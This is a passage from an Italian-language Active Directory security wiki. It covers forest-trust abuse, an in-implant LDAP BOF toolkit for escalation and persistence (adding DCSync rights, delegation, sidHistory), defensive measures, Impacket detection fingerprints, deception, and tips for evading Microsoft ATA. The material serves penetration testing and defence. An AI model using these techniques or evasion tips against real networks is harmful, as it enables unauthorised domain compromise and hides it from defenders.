### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Dominio di una foresta esterna: unidirezionale (in uscita)

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

In questo scenario, **il tuo dominio** **concede fiducia** a un’**entità** di **un altro dominio**.

Tuttavia, quando un **dominio è considerato attendibile** dal dominio che concede la fiducia, il dominio attendibile **crea un utente** con un **nome prevedibile** che utilizza **la password della relazione di trust**. Ciò significa che è possibile **accedere a un utente del dominio che concede la fiducia per entrare in quello attendibile** , enumerarlo e provare a ottenere ulteriori privilegi:


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

Un altro modo per compromettere il dominio attendibile consiste nell’individuare un [**collegamento SQL attendibile**](abusing-ad-mssql.md#mssql-trusted-links) creato nella **direzione opposta** rispetto alla relazione di trust tra i domini (caso non molto comune).

Un altro modo per compromettere il dominio attendibile consiste nell’attendere su una macchina in cui un **utente del dominio attendibile può accedere** per effettuare l’accesso tramite **RDP**. A quel punto, l’attaccante potrebbe iniettare codice nel processo della sessione RDP e **accedere da lì al dominio di origine della vittima** .\
Inoltre, se la **vittima ha montato il proprio disco rigido**, l’attaccante potrebbe salvare **backdoor** nella **cartella di avvio del disco rigido** dal processo della **sessione RDP** . Questa tecnica è chiamata **RDPInception.**


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>Mitigazione degli abusi di trust di dominio

### <span class="translation-source-anchor" id="sid-filtering"></span>**Filtro SID:**

- Il rischio di attacchi che sfruttano l’attributo SID History attraverso i trust tra foreste è mitigato dal filtro SID, attivato per impostazione predefinita su tutti i trust tra foreste. Questo si basa sull’assunto che i trust all’interno di una foresta siano sicuri, considerando la foresta, e non il dominio, come confine di sicurezza, secondo la posizione di Microsoft.
- Tuttavia, c’è un inconveniente: il filtro SID può compromettere il funzionamento di applicazioni e l’accesso degli utenti, portando talvolta alla sua disattivazione.

### <span class="translation-source-anchor" id="selective-authentication"></span>**Autenticazione selettiva:**

- Per i trust tra foreste, l’uso dell’autenticazione selettiva garantisce che gli utenti delle due foreste non vengano autenticati automaticamente. Sono invece necessarie autorizzazioni esplicite affinché gli utenti possano accedere ai domini e ai server della foresta o del dominio che concede il trust.
- È importante notare che queste misure non proteggono dallo sfruttamento del contesto di denominazione Configuration scrivibile (NC) né dagli attacchi all’account di trust.

[**Ulteriori informazioni sui trust di dominio su ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>Abuso di AD basato su LDAP tramite impianti sull’host

La [raccolta LDAP BOF](https://github.com/P0142/LDAP-Bof-Collection) reimplementa primitive LDAP in stile bloodyAD sotto forma di Beacon Object File x64, eseguiti interamente all’interno di un impianto sull’host (ad es., Adaptix C2). Gli operatori compilano il pacchetto con `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make`, caricano `ldap.axs` e poi chiamano `ldap <subcommand>` dal beacon. Tutto il traffico usa il contesto di sicurezza dell’accesso corrente tramite LDAP (389) con firma/cifratura oppure LDAPS (636) con attendibilità automatica dei certificati, senza necessità di proxy SOCKS o artefatti su disco.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>Enumerazione LDAP dal lato dell’impianto

- `get-users`, `get-computers`, `get-groups`, `get-usergroups` e `get-groupmembers` risolvono nomi brevi e percorsi OU in DN completi e scaricano gli oggetti corrispondenti.
- `get-object`, `get-attribute` e `get-domaininfo` recuperano attributi arbitrari (inclusi i descrittori di sicurezza) e i metadati della foresta e del dominio da `rootDSE`.
- `get-uac`, `get-spn`, `get-delegation` e `get-rbcd` mostrano direttamente da LDAP i candidati agli attacchi di roasting, le impostazioni di delega e i descrittori esistenti di [delega vincolata basata sulle risorse](resource-based-constrained-delegation.md).
- `get-acl` e `get-writable --detailed` analizzano la DACL per elencare i soggetti, i diritti (GenericAll/WriteDACL/WriteOwner/scrittura di attributi) e l’ereditarietà, indicando subito i bersagli per l’escalation dei privilegi tramite ACL.

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>Primitive di scrittura LDAP per escalation e persistenza

- I BOF per la creazione di oggetti (`add-user`, `add-computer`, `add-group`, `add-ou`) consentono all’operatore di predisporre nuovi principal o account macchina ovunque siano disponibili autorizzazioni sull’OU. `add-groupmember`, `set-password`, `add-attribute` e `set-attribute` consentono di dirottare direttamente i bersagli una volta individuati i diritti di scrittura delle proprietà.
- Comandi incentrati sulle ACL, come `add-ace`, `set-owner`, `add-genericall`, `add-genericwrite` e `add-dcsync`, trasformano i diritti WriteDACL/WriteOwner su qualsiasi oggetto AD in reimpostazioni delle password, controllo dell’appartenenza ai gruppi, o privilegi di replica DCSync, senza lasciare artefatti PowerShell/ADSI. Le controparti `remove-*` ripuliscono le ACE iniettate.

### <span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>Delega, attacchi Kerberoast e abuso di Kerberos

- `add-spn`/`set-spn` rendono immediatamente un utente compromesso vulnerabile a Kerberoast; `add-asreproastable` (modifica UAC) lo contrassegna per gli attacchi AS-REP Roasting senza modificare la password.
- Le macro di delega (`add-delegation`, `set-delegation`, `add-constrained`, `add-unconstrained`, `add-rbcd`) riscrivono `msDS-AllowedToDelegateTo`, i flag UAC o `msDS-AllowedToActOnBehalfOfOtherIdentity` dal beacon, abilitando percorsi di attacco con delega vincolata/non vincolata/RBCD ed eliminando la necessità di usare PowerShell remoto o RSAT.

### <span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>Iniezione di sidHistory, spostamento di OU e definizione della superficie di attacco

- `add-sidhistory` inietta SID privilegiati nella cronologia SID di un'entità controllata (vedi [Iniezione di SID-History](sid-history-injection.md)), fornendo l'ereditarietà degli accessi in modo furtivo e interamente tramite LDAP/LDAPS.
- `move-object` modifica il DN/OU di computer o utenti, consentendo a un attaccante di portare gli asset sotto diritti delegati prima di usare `set-password`, `add-groupmember` o `add-spn`. Vedi [Spostamento di OU e diritti ereditati](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions) per informazioni sulle autorizzazioni di spostamento e i controlli di ereditarietà.
- I comandi di rimozione con ambito ristretto (`remove-attribute`, `remove-delegation`, `remove-rbcd`, `remove-uac`, `remove-groupmember` ecc.) consentono un rapido ripristino dopo che l'operatore ha raccolto credenziali o impostato la persistenza, riducendo al minimo la telemetria.

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD -> Azure e Azure -> AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>Alcune difese generali

[**Scopri qui come proteggere le credenziali.**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**Misure difensive per la protezione delle credenziali**

- **Limitazioni per gli amministratori di dominio**: si consiglia di consentire agli amministratori di dominio di accedere solo ai controller di dominio, evitando di usarli su altri host.
- **Privilegi degli account di servizio**: per garantire la sicurezza, i servizi non devono essere eseguiti con privilegi di amministratore di dominio (DA).
- **Limitazione temporale dei privilegi**: per le attività che richiedono privilegi DA, la durata deve essere limitata. È possibile farlo nel modo seguente: `Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **Mitigazione dei relay LDAP**: controllare gli ID evento 2889/3074/3075 e quindi applicare la firma LDAP e il channel binding LDAPS su controller di dominio e client per bloccare i tentativi di attacco MITM/relay LDAP.

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Rilevamento delle impronte a livello di protocollo delle attività di Impacket

Se si vuole rilevare le tecniche d'attacco comuni in AD, **non basarsi soltanto sugli artefatti controllati dall'operatore** , come binari rinominati, nomi di servizi, file batch temporanei o percorsi di output. Definire una baseline di come i client Windows legittimi generano il traffico [Kerberos](kerberos-authentication.md), [NTLM](../ntlm/README.md), SMB, LDAP, DCE/RPC e WMI, quindi cercare **peculiarità di implementazione** che persistono anche dopo che l'operatore modifica `psexec.py`, `wmiexec.py`, `dcomexec.py`, `atexec.py` o `ntlmrelayx.py`.<sup>[[8]](#references)</sup>

- **Indicatori autonomi ad alta affidabilità** (dopo averli verificati rispetto alla propria baseline):
  - DCE/RPC autenticato con `auth_context_id = 79231 + ctx_id`
  - Padding di autenticazione DCE/RPC composto da `0xff`
  - LDAP Kerberos-bound, con cui un `AP-REQ` Kerberos grezzo viene inserito direttamente in `mechToken` SPNEGO
  - richieste di negoziazione SMB2/3 con valori `ClientGuid` dall’aspetto ASCII
  - `IWbemLevel1Login::NTLMLogin` WMI che usa lo spazio dei nomi non standard `//./root/cimv2`
  - valori nonce Kerberos hardcoded
- **Meglio come funzionalità di correlazione/punteggio**:
  - elenchi di etype Kerberos scarni o duplicati, `PA-DATA` insoliti/mancanti oppure ordinamento degli etype TGS-REQ diverso da quello nativo di Windows
  - messaggi NTLM Type 1 privi di informazioni sulla versione o messaggi Type 3 con nomi host nulli
  - NTLMSSP grezzo trasportato in DCE/RPC anziché in SPNEGO, trailer di verifica DCE/RPC mancanti oppure OID SPNEGO/Kerberos non corrispondenti
  - più caratteristiche di questo tipo rilevate sullo stesso host/utente/sessione/intervallo temporale sono molto più significative di qualsiasi singolo campo debole
- **Usare come arricchimento, non come avvisi autonomi**:
  - nomi di file predefiniti, percorsi di output, nomi di servizio casuali, nomi di file batch temporanei, nomi di account computer predefiniti e stringhe HTTP/WebDAV/RDP/MSSQL specifiche degli strumenti
  - gli operatori possono modificarli facilmente; è preferibile usarli per spiegare perché un cluster tra protocolli è sospetto
- **Note operative**:
  - alcuni di questi segnali richiedono traffico decrittografato, analisi di [PCAP/Zeek](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md), ETW o visibilità lato servizio
  - convalidare rispetto a client Samba/Linux, appliance e software legacy prima di trasformarli in avvisi
  - promuovere i rilevamenti da arricchimento -> ricerca proattiva -> avvisi man mano che aumenta la fiducia nella baseline

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**Implementazione delle tecniche di deception**

- L’implementazione della deception consiste nel predisporre trappole, come utenti o computer esca, con caratteristiche quali password che non scadono o contrassegnate come Trusted for Delegation. Un approccio dettagliato include la creazione di utenti con diritti specifici o la loro aggiunta a gruppi con privilegi elevati.<sup>[[2]](#references)</sup>
- Un esempio pratico consiste nell’usare strumenti come: `Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- Ulteriori informazioni sulla distribuzione delle tecniche di deception sono disponibili in [Deploy-Deception su GitHub](https://github.com/samratashok/Deploy-Deception).

### <span class="translation-source-anchor" id="identifying-deception"></span>**Individuazione della deception**

- **Per gli oggetti utente**: tra gli indicatori sospetti figurano ObjectSID atipici, accessi poco frequenti, date di creazione e un numero ridotto di tentativi di password errati.
- **Indicatori generali**: confrontare gli attributi dei potenziali oggetti esca con quelli degli oggetti autentici può rivelare incongruenze. Strumenti come [HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster) possono aiutare a individuare queste deception.

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**Elusione dei sistemi di rilevamento**

- **Elusione del rilevamento di Microsoft ATA**:
  - **Enumerazione degli utenti**: evitare l’enumerazione delle sessioni sui controller di dominio per impedire il rilevamento da parte di ATA.
  - **Impersonificazione dei ticket**: l’utilizzo di chiavi **aes** per la creazione dei ticket aiuta a eludere il rilevamento, evitando il downgrade a NTLM.
  - **Attacchi DCSync**: si consiglia di eseguire l’attacco da un computer che non sia un controller di dominio per evitare il rilevamento da parte di ATA, poiché l’esecuzione diretta da un controller di dominio attiverà degli avvisi.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Guida agli attacchi ai trust di dominio](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Falsificare i trust per ingannare in Active Directory](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [Da amministratore di dominio ad amministratore aziendale](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [Raccolta LDAP BOF – toolkit LDAP in memoria per lo sfruttamento di Active Directory](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! Trasformare gli hash NTLM in una wordlist](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [Barbhack 2025 CTF (NetExec AD Lab) – Pirati](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – Analisi approfondita di Impacket](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon: assumere il controllo degli account di Active Directory tramite Netlogon](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft - Come gestire le modifiche alle connessioni del canale sicuro Netlogon associate a CVE-2020-1472](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [Un viaggio alla scoperta delle interfacce Null Session e MS-RPC dimenticate](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [Il filtro SID è un confine di sicurezza tra domini? (Parte 4) - Analisi dell’elusione del filtro SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [Il filtro SID è un confine di sicurezza tra domini? (Parte 5) - Attacco ai trust Golden GMSA: dal dominio figlio a quello padre](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [Il filtro SID è un confine di sicurezza tra domini? (Parte 6) - Attacco ai trust tramite modifica dello schema: dal dominio figlio a quello padre](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [Da DA a EA con ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [Da amministratori del dominio figlio ad amministratori aziendali in 5 minuti sfruttando AD CS: seguito](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [Un ACE nella manica: progettare backdoor DACL per Active Directory](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [Codice sorgente del modulo pre2k di NetExec](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [Microsoft ADSchema - attributo msDS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf - HTB Pirata](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
